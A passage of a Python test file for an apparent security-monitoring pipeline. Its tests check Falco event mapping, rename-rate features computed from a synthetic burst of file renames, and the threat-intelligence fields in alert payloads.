                              fd_name="/root/x", cmdline="x", rule="AIRDR some future rule")
    with caplog.at_level("WARNING"):
        assert faust_app._falco_event_to_raw_event(event).auditd_syscall == "write"
        faust_app._falco_event_to_raw_event(event)
    assert sum("Unmapped Falco rule" in r.message for r in caplog.records) == 1


def test_rename_burst_now_produces_nonzero_rename_rate() -> None:
    from backend.ml_scoring import build_live_windows
    events = [
        _rename_event(f"2026-12-03T10:08:17.{200000 + i * 1000:06d}000Z", pid=4951,
                      old=f"/srv/db-data/f{i}", new=f"/srv/db-data/f{i}.798d4466d5588808")
        for i in range(29)
    ]
    windows = build_live_windows([faust_app._falco_event_to_raw_event(e) for e in events])
    row = windows.row(0, named=True)
    assert row["rename_rate"] > 0
    assert row["new_extension_rate"] > 0


def test_trigger_payload_carries_threat_intel_summary():
    # 2026-12-04: the dashboard's Threat Intelligence page reads
    # trigger.threat_intel (provider, verdict, abuse.ch fields).
    from ml_pipeline.faust_app.app import _build_trigger_payload

    ti = {"indicator": "ab" * 32, "indicator_type": "hash", "source": "m4", "verdict": "malicious", "providers": []}
    payload = _build_trigger_payload({"host": "airdr-target", "entity": "airdr-target:1", "risk_tier": "high", "threat_intel": ti})
    assert payload["threat_intel"] == ti
    assert "threat_intel" not in _build_trigger_payload({"host": "h", "entity": "h:1", "risk_tier": "low"})
